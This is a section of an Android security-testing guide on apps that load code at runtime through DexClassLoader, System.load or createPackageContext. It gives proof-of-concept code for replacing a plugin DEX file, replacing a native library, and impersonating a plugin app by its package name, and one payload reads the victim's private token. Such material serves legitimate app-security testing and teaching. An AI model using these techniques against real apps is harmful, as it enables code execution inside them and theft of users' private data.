---
title: "Code loaded at runtime"
---

> **Note**: this section requires a full understanding of [Untrusted files and URIs](IPC/untrusted files and uris.html).

## Overview

Normally the code of an app is inside its APK, and Android verifies the signature of the APK when the app is installed. However, an app can also load other code while it's running, for example a plugin, an update downloaded from a server or a native library.

The signature of the APK doesn't cover this code. If we can replace it, our code runs inside the app: it has the same UID, the same permissions and access to all its private files.

So the question is: **who can write the code that the app will load?** First look for the places where the code is loaded:

```sh
grep -rnE "DexClassLoader|PathClassLoader|System\.load\(|createPackageContext" .
```

Then look at where the file comes from:

* **Private directory of the app**: we need another vulnerability that lets us write a file there.
* **External storage**: other apps may be able to write there too.
* **Downloaded file**: check if the connection can be intercepted and if the app verifies the file before loading it.
* **Another app**: check how the app recognizes it. The package name alone proves nothing.

---

## Vulnerabilities

### Replace a DEX file

Let's say that the app `com.example.victim` has the following activity:

```java
public class PluginActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        File file = new File(getFilesDir(), "plugin.jar");
        DexClassLoader loader = new DexClassLoader(file.getPath(), null, null, getClassLoader());
        try {
            Class<?> plugin = loader.loadClass("com.example.plugin.Plugin");
            plugin.getMethod("run", Context.class).invoke(null, this);
        } catch (ReflectiveOperationException e) {
            throw new RuntimeException(e);
        }
    }
}
```

The app loads `plugin.jar` from its private directory and calls the method `run()` of the class `com.example.plugin.Plugin`. The key point is that it doesn't check the file before loading it. The developer assumes that nobody else can write in that directory, but one vulnerability like a path traversal in a file name is enough.

The activity doesn't need to be exported: we only have to replace the file and wait for the app to load it.

We create a class with the same name and the same method. As a proof, it reads a private file of the victim:

```java
package com.example.plugin;

public class Plugin {
    public static void run(Context context) {
        File file = new File(context.getFilesDir(), "token.txt");
        try (BufferedReader reader = new BufferedReader(new FileReader(file))) {
            Log.d("Attacker", "UID " + Process.myUid() + ", token: " + reader.readLine());
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }
}
```

Then we compile it in the DEX format. `android.jar` is in the `platforms` directory of the Android SDK, `d8` in `build-tools`:

```sh
javac -source 8 -target 8 -cp android.jar -d classes Plugin.java
d8 --lib android.jar --output plugin.jar classes/com/example/plugin/Plugin.class
```

Now we overwrite `/data/data/com.example.victim/files/plugin.jar` with our file. The next time the app loads the plugin, it runs our code.

**Requirements:**

* The app has `targetSdkVersion` < 34 or it's installed on Android 13 or lower. In the other cases, [Android refuses to load a DEX file that is writable](https://developer.android.com/about/versions/14/behavior-changes-14#safer-dynamic-code-loading), and the file we have just written is writable.
  * Look at when the app calls `setReadOnly()`. If it does it just before loading the file, instead of when it creates it, our file becomes read-only too and Android loads it.

### Replace a native library

The same problem exists with native libraries:

```java
public class CodecActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        File file = new File(getFilesDir(), "libcodec.so");
        System.load(file.getPath());
    }
}
```

`System.load()` receives the full path of the library, so it can load a file outside the APK. In this case we don't need to know the functions that the app will call: `JNI_OnLoad` is executed as soon as the library is loaded.

```c
#include <jni.h>
#include <unistd.h>
#include <android/log.h>

JNIEXPORT jint JNI_OnLoad(JavaVM *vm, void *reserved) {
    __android_log_print(ANDROID_LOG_DEBUG, "Attacker", "UID %d", getuid());
    return JNI_VERSION_1_6;
}
```

> **Note**: the library must be compiled for the architecture of the device. You can check it with `adb shell getprop ro.product.cpu.abi`.

**Requirements:**

* The app has `targetSdkVersion` < 37 or it's installed on Android 16 or lower. The protection of the previous case was [extended to native libraries only with Android 17](https://developer.android.com/about/versions/17/behavior-changes-17). So an app with `targetSdkVersion` 34, 35 or 36 is protected against the replacement of a DEX file, but not of a `.so` file.

### Impersonate the app that contains the code

Some apps are divided into several APKs: the main app and one or more plugins that the user can install separately. Let's say that `com.example.victim` loads its plugin in this way:

```java
public class ExternalPluginActivity extends Activity {
    @Override
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        try {
            Context context = createPackageContext("com.example.victim.plugin",
                    Context.CONTEXT_INCLUDE_CODE | Context.CONTEXT_IGNORE_SECURITY);
            Class<?> plugin = context.getClassLoader().loadClass("com.example.plugin.Plugin");
            plugin.getMethod("run", Context.class).invoke(null, this);
        } catch (PackageManager.NameNotFoundException e) {
            // The plugin is not installed
        } catch (ReflectiveOperationException e) {
            throw new RuntimeException(e);
        }
    }
}
```

`createPackageContext()` gives access to another installed app. The two flags are important:

* `CONTEXT_INCLUDE_CODE`: the code of the other app can be loaded.
* `CONTEXT_IGNORE_SECURITY`: it's loaded even if the other app is signed by a different developer. Without it, Android throws a `SecurityException`.

The app recognizes the plugin only by its package name. If the real plugin is not installed on the device, we can create an app with the package name `com.example.victim.plugin` and put our `Plugin` class inside it. In this case we don't need to write any file.

If we don't know which class the app loads, we can use `android:appComponentFactory`. It's a class that Android creates together with the class loader, so our code runs as soon as the victim calls `getClassLoader()`:

```xml
<application android:appComponentFactory="com.example.plugin.Factory">
</application>
```

```java
package com.example.plugin;

public class Factory extends AppComponentFactory {
    public Factory() {
        Log.d("Attacker", "Factory, UID " + Process.myUid());
    }
}
```
